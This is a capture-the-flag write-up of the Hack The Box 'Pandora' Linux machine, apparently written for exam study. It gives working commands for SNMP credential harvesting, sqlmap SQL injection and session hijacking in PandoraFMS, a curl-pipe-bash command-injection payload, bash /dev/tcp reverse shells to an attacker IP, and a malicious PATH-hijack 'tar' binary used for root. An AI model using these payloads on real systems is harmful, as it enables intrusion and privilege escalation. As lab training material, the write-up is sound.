---
title: "HTB - Pandora"
machine: Pandora
os: Linux
difficulty: Easy
ip: 10.10.11.136
release_date: 2022-05-21
author: dotguy
machine_authors: [TheCyberGeek, dmw0ng]
tags: [htb, linux, easy, snmp, sqli, pandora-fms, port-forwarding, path-hijacking, suid]
skills_learned: [SNMP enumeration, Port forwarding, SQL injection, Lateral movement, Reversing, PATH variable injection]
status: rooted
---

# HTB - Pandora

> [!info] Synopsis
> Pandora is an **Easy**-rated Linux machine. Nmap reveals SSH, an Apache web server, and (via UDP scan) SNMP. Enumerating SNMP leaks a cleartext credential pair for user `daniel`, which is valid over SSH. Host enumeration uncovers a second vhost (`pandora.conf`) serving **PandoraFMS** internally on `localhost:80`, reachable only via a dynamic SSH port forward. PandoraFMS `v7.0NG.742_FIX_PERL2020` is vulnerable to an **auth-bypass SQL injection** in `chart_generator.php`, which lets us dump session tokens and hijack the session of the higher-privileged user `matt`. From there, an authenticated **RCE** in the Events module (`ajax.php`) gives a reverse shell as `matt`. Root is obtained by abusing a SUID binary (`/usr/bin/pandora_backup`) that calls `tar` without an absolute path — classic **PATH variable hijacking**.

**Target:** `10.10.11.136` (`panda.htb`)
**Attacker tunnel/callback IP:** `10.10.14.6` (example — replace with your tun0)

---

## 1. Enumeration

### 1.1 TCP port scan

```bash
nmap -p- --min-rate=1000 -T4 $IP
```

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Service/version detection on the open ports:

```bash
nmap -p 22,80 -sC -sV 10.10.11.136
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Play | Landing
|_http-server-header: Apache/2.4.41 (Ubuntu)
```

> [!tip] Flags used
> - `-p-` : scan all 65535 TCP ports
> - `--min-rate` : minimum packets/sec, speeds up the scan
> - `-sV` : service/version detection
> - `-sC` : default NSE script scan

### 1.2 UDP port scan

Only two TCP ports for an "Easy" box is a strong hint to check UDP too:

```bash
nmap -sU 10.10.11.136
```

```
PORT     STATE         SERVICE
161/udp  open          snmp
69/udp   open|filtered tftp
139/udp  open|filtered netbios-ssn
500/udp  open|filtered isakmp
```

➡ **Port 161/udp (SNMP) is open** — this is the pivot point for initial access.

### 1.3 Web enumeration (port 80)

Visiting `http://10.10.11.136` in the browser lands on a static "Play" landing page — no exploitable functionality (no login, no forms, no interesting endpoints).

![PLAY landing page on port 80](images/pandora/01-play-landing-page.png)

---

## 2. Initial Foothold — SNMP Enumeration

### 2.1 What is SNMP?

> [!note] SNMP (Simple Network Management Protocol)
> A framework for querying a device's performance and configuration. It manages/monitors networked devices by exposing configuration data as remotely-queryable **variables** (OIDs). Community strings (`public`/`private` by default) act as weak authentication.

### 2.2 Walking the SNMP tree

```bash
snmpwalk -v 1 -c public 10.10.11.136
```

Buried in the output is a host-check script that is passing **cleartext credentials** on the command line — SNMP is exposing process arguments:

```
iso.3.6.1.2.1.25.4.2.1.5.1001 = STRING: "-k start"
iso.3.6.1.2.1.25.4.2.1.5.1106 = STRING: "-u daniel -p HotelBabylon23"
iso.3.6.1.2.1.25.4.2.1.5.1134 = STRING: "-k start"
iso.3.6.1.2.1.25.4.2.1.5.1180 = STRING: "-k start"
```

> [!success] Credentials obtained
> ```
> user: daniel
> pass: HotelBabylon23
> ```

### 2.3 SSH access as `daniel`

```bash
ssh daniel@10.10.11.136
```

Login succeeds. `user.txt` sits in `/home/matt`, unreadable by `daniel` — lateral movement to `matt` is required.

```
$ ls -al /home/matt/
-rw-r----- 1 root matt   33 May 19 19:28 user.txt

$ cat /home/matt/user.txt
cat: user.txt: Permission denied
```

---

## 3. Lateral Movement — `daniel` → `matt`

### 3.1 Discovering a second vhost

```
$ ls -al /var/www/
drwxr-xr-x  3 root root 4096 Dec  7 14:32 html
drwxr-xr-x  3 matt matt 4096 Dec  7 14:32 pandora
```

Reading Apache's enabled vhosts:

```bash
cat /etc/apache2/sites-enabled/pandora.conf
```

```apacheconf
<VirtualHost localhost:80>
  ServerAdmin admin@panda.htb
  ServerName pandora.panda.htb
  DocumentRoot /var/www/pandora
  AssignUserID matt matt
  <Directory /var/www/pandora>
    AllowOverride All
  </Directory>
  ErrorLog /var/log/apache2/error.log
  CustomLog /var/log/apache2/access.log combined
</VirtualHost>
```

➡ A second site, running as **`matt`**, is bound to `localhost:80` — only reachable from inside the box.

### 3.2 Dynamic port forward (SOCKS proxy over SSH)

```bash
ssh -D 9090 daniel@10.10.11.136
```

> `-D` opens a local **dynamic** (SOCKS) application-level port forward on `9090`.

Configure the FoxyProxy browser extension to route through this SOCKS5 proxy:

![FoxyProxy SOCKS5 proxy configuration pointing to 127.0.0.1:9090](images/pandora/02-foxyproxy-socks-config.png)

Browsing to `http://localhost/` through the proxy now reveals a **PandoraFMS** login page:

![PandoraFMS login page reached via the SSH SOCKS tunnel](images/pandora/03-pandorafms-login-page.png)

The footer discloses the exact build: **`v7.0NG.742_FIX_PERL2020`**.

### 3.3 CVE research

Googling that build string surfaces a public advisory: PandoraFMS ≤ 7.0NG.742 suffers from an **unauthenticated SQL injection → auth bypass** via the `session_id` parameter in `include/chart_generator.php`, plus a separate **authenticated RCE** in the Events module. Both are chained here.

### 3.4 SQL injection via `chart_generator.php`

To route `sqlmap`'s traffic through the SSH SOCKS tunnel, use `proxychains`. Add the tunnel to `/etc/proxychains4.conf`:

```ini
[ProxyList]
socks5  127.0.0.1 9090 daniel HotelBabylon23
```

**Enumerate the current database:**

```bash
proxychains sqlmap \
  --url="http://localhost/pandora_console/include/chart_generator.php?session_id=''" \
  --current-db
```

```
back-end DBMS: MySQL >= 5.0 (MariaDB fork)
current database: 'pandora'
```

**Enumerate tables:**

```bash
proxychains sqlmap \
  --url="http://localhost/pandora_console/include/chart_generator.php?session_id=''" \
  -D pandora --tables
```

```
Database: pandora
[178 tables]
+---------------------------+
| taddress                  |
| taddress_agent             |
| tagent_access               |
| tagent_custom_data           |
| ...
| tsessions_php                |
+---------------------------+
```

**Dump `tsessions_php`** to steal a live session token for a privileged user:

```bash
proxychains sqlmap \
  --url="http://localhost/pandora_console/include/chart_generator.php?session_id=''" \
  -T tsessions_php --dump
```

```
Table: tsessions_php
[48 entries]
+----------------------------+----------------------------------------------------+------------+
| id_session                 | data                                                | last_active|
+----------------------------+----------------------------------------------------+------------+
| 346uqacafar8pipuppubqet7ut  | id_usuario|s:6:"daniel";                           | 1638540332 |
| g4e01qdgk36mfdh90hvcc54umq  | id_usuario|s:4:"matt";alert_msg|a:0:{}new_chat|b:0;| 1638796349 |
+----------------------------+----------------------------------------------------+------------+
```

➡ Session `g4e01qdgk36mfdh90hvcc54umq` belongs to **`matt`**.

### 3.5 Session hijack

Supply that value as the `session_id` cookie/query param and browse to the console home page:

```
http://localhost/pandora_console/include/chart_generator.php?session_id=g4e01qdgk36mfdh90hvcc54umq
```

![Session ID smuggled in as a URL parameter](images/pandora/04-session-id-url.png)

We are now authenticated to the PandoraFMS console **as `matt`**:

![Logged into PandoraFMS as user matt](images/pandora/05-pandorafms-dashboard-matt.png)

### 3.6 Authenticated RCE in the Events module

The account has no file-upload rights, ruling out the well-known PHAR-deserialization RCE. A second disclosure describes an **RCE via the Events AJAX endpoint** (`ajax.php`) — command injection through the `target` parameter, requiring `/` to be URL-encoded.

Intercept the "Events" sidebar request in Burp (SOCKS proxy configured under *User options → SOCKS Proxy*, pointing at `127.0.0.1:9090`):

![Burp Suite configured to route through the SSH SOCKS proxy](images/pandora/06-burpsuite-socks-config.png)

Modify the captured `POST /pandora_console/ajax.php` request:

```http
POST /pandora_console/ajax.php HTTP/1.1
Host: localhost
Cookie: PHPSESSID=5kql0v8hq13cqfbfoiak2icj5b
Content-Type: application/x-www-form-urlencoded

page=include%2fajax%2fevents&perform_event_response=10000000&target=whoami&response_id=1
```

The response body reflects `matt` — confirming RCE:

![whoami output reflected in the HTTP response, confirming RCE](images/pandora/07-burp-whoami-request-response.png)

### 3.7 Reverse shell as `matt`

To avoid bad-character issues with a raw reverse-shell one-liner in the request body, host a shell script and pull it with `curl | bash`.

**`shell.sh`** (served locally):

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.6/1337 0>&1
```

```bash
python3 -m http.server 80
```

**RCE payload** (`target` parameter, `/` URL-encoded as `%2f`):

```
curl+10.10.14.6:80/shell.sh|bash
```

Full malicious body:

```http
page=include%2fajax%2fevents&perform_event_response=10000000&target=curl+10.10.14.6:80/shell.sh|bash&response_id=1
```

![Burp request with the curl-pipe-bash RCE payload in the target field](images/pandora/08-burp-rce-payload-curl.png)

Catch the callback:

```bash
nc -nvlp 1337
```

```
connect to [10.10.14.6] from (UNKNOWN) [10.10.11.136] 60624
matt@pandora:/var/www/pandora/pandora_console$ id
uid=1000(matt) gid=1000(matt) groups=1000(matt)
```

```bash
cat /home/matt/user.txt   # user flag
```

---

## 4. Privilege Escalation — `matt` → `root`

### 4.1 Hunting SUID binaries

```bash
find / -perm -4000 2>/dev/null
```

```
/usr/bin/sudo
/usr/bin/pkexec
/usr/bin/pandora_backup    ← non-standard, stands out
/usr/bin/passwd
/usr/bin/su
...
```

```bash
ls -al /usr/bin/pandora_backup
```

```
-rwsr-x--- 1 root matt 16816 Dec  3 15:58 /usr/bin/pandora_backup
```

Owned by `root`, SUID bit set, executable by group `matt` — running it should execute **as root**.

### 4.2 Breaking out of the restricted shell

Direct execution fails on a permissions error inside `/root`:

```bash
/usr/bin/pandora_backup
```

```
tar: /root/.backup/pandora-backup.tar.gz: Cannot open: Permission denied
tar: Error is not recoverable: exiting now
```

The interactive shell also behaves like a **restricted shell**. Escape it using the `at` GTFOBins technique:

```bash
echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" | at now; tail -f /dev/null
```

```
job 2 at Thu May 19 22:17:00 2022
$ id
uid=1000(matt) gid=1000(matt) groups=1000(matt)
```

Upgrade to a full TTY:

```bash
python -c "import pty;pty.spawn('/bin/bash')"
```

### 4.3 Binary analysis

Executing the binary from a real shell now succeeds and shows a PandoraFMS backup being created:

```bash
/usr/bin/pandora_backup
```

```
/var/www/pandora/pandora_console/vendor/egulias/email-validator/phpunit.xml.dist
/var/www/pandora/pandora_console/vendor/egulias/email-validator/LICENSE
/var/www/pandora/pandora_console/ws.php
Backup successful!
Terminating program!
```

Pull the binary locally for static analysis:

```bash
# attacker
nc -nvlp 1234 > pandora_backup

# target
nc 10.10.14.6 1234 < pandora_backup
```

```bash
strings pandora_backup
```

```
PandoraFMS Backup Utility
Now attempting to backup PandoraFMS client
tar -cvf /root/.backup/pandora-backup.tar.gz /var/www/pandora/pandora_console/*
Backup failed!
Check your permissions!
Backup successful!
Terminating program!
```

➡ The binary calls **`tar`** without an absolute path (`/usr/bin/tar`). Since it's SUID root, this is a textbook **PATH variable hijack**.

### 4.4 PATH variable hijacking

> [!note] What is PATH hijacking?
> `$PATH` is an ordered list of directories bash searches (left to right) for a command run without an absolute path. If an attacker-writable directory appears earlier in `$PATH` than the intended binary's real directory, and the attacker drops a same-named executable there, their file runs instead — inheriting whatever privileges the calling (SUID) process has.

**1. Plant a malicious `tar` in `/tmp`:**

```bash
cat > /tmp/tar << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.6/4444 0>&1
EOF
chmod +x /tmp/tar
```

**2. Prepend `/tmp` to `$PATH`:**

```bash
export PATH=/tmp:$PATH
echo $PATH
# /tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

**3. Catch the shell, then trigger the SUID binary:**

```bash
# attacker
nc -nvlp 4444
```

```bash
# target
/usr/bin/pandora_backup
```

```
PandoraFMS Backup Utility
Now attempting to backup PandoraFMS client
```

**4. Root shell received:**

```
listening on [any] 4444 ...
connect to [10.10.14.6] from (UNKNOWN) [10.10.11.136] 47294
root@pandora:/tmp# id
uid=0(root) gid=1000(matt) groups=1000(matt)
```

```bash
cat /root/root.txt   # root flag
```

---

## 5. Attack Chain Summary

```mermaid
flowchart TD
    A[Nmap TCP: 22, 80] --> B[Nmap UDP: 161 SNMP open]
    B --> C[snmpwalk leaks daniel:HotelBabylon23]
    C --> D[SSH as daniel]
    D --> E[pandora.conf reveals internal vhost on matt:80]
    E --> F[SSH -D dynamic SOCKS tunnel]
    F --> G[PandoraFMS 7.0NG.742 login page]
    G --> H[SQLi in chart_generator.php via sqlmap]
    H --> I[Dump tsessions_php - steal matt session_id]
    I --> J[Session hijack - authenticated as matt]
    J --> K[Authenticated RCE via ajax.php Events endpoint]
    K --> L[Reverse shell as matt - user.txt]
    L --> M[SUID /usr/bin/pandora_backup found]
    M --> N[at GTFOBins - break restricted shell]
    N --> O[strings reveals relative call to tar]
    O --> P[PATH hijack - malicious /tmp/tar]
    P --> Q[Execute pandora_backup as matt]
    Q --> R[root shell - root.txt]
```

---

## 6. Cheat Sheet / Key Commands

| Stage | Command |
|---|---|
| Full TCP scan | `nmap -p- --min-rate=1000 -T4 $IP` |
| Service scan | `nmap -p 22,80 -sC -sV $IP` |
| UDP scan | `nmap -sU $IP` |
| SNMP walk | `snmpwalk -v 1 -c public $IP` |
| Dynamic port forward | `ssh -D 9090 daniel@$IP` |
| Proxied sqlmap | `proxychains sqlmap --url="..." --current-db / --tables / -T <tbl> --dump` |
| Restricted shell escape | `echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" \| at now; tail -f /dev/null` |
| TTY upgrade | `python -c "import pty;pty.spawn('/bin/bash')"` |
| Find SUID binaries | `find / -perm -4000 2>/dev/null` |
| Exfil binary via nc | `nc -nvlp 1234 > out` (local) / `nc <IP> 1234 < file` (remote) |
| PATH hijack | `export PATH=/tmp:$PATH` + malicious binary dropped in `/tmp` |

---

## 7. Lessons Learned

- **SNMP community strings** (`public`) can leak far more than device metrics — here, full process arguments including cleartext credentials. Always UDP scan, never skip 161.
- **Internal-only vhosts** (`AssignUserID`, `localhost`-bound `VirtualHost`) are a common privilege-separation pattern in HTB boxes — Apache config files are gold once you have any shell.
- **SQLi → session table dump** is a fast route to privilege escalation *within* a web app when session storage (`tsessions_php`) is directly queryable.
- **SUID binaries calling external tools by relative name** (`tar` instead of `/usr/bin/tar`) are a direct path to root if any writable directory precedes the real one in `$PATH`. Always `strings` unknown SUID binaries.
- `at` is a classic GTFOBins primitive for escaping restricted shells (`rbash`) when it's present and executable.

---

*Notes compiled from the official HTB Pandora writeup (Doc No. D22.100.174, prepared by dotguy) for CPTS exam prep.*
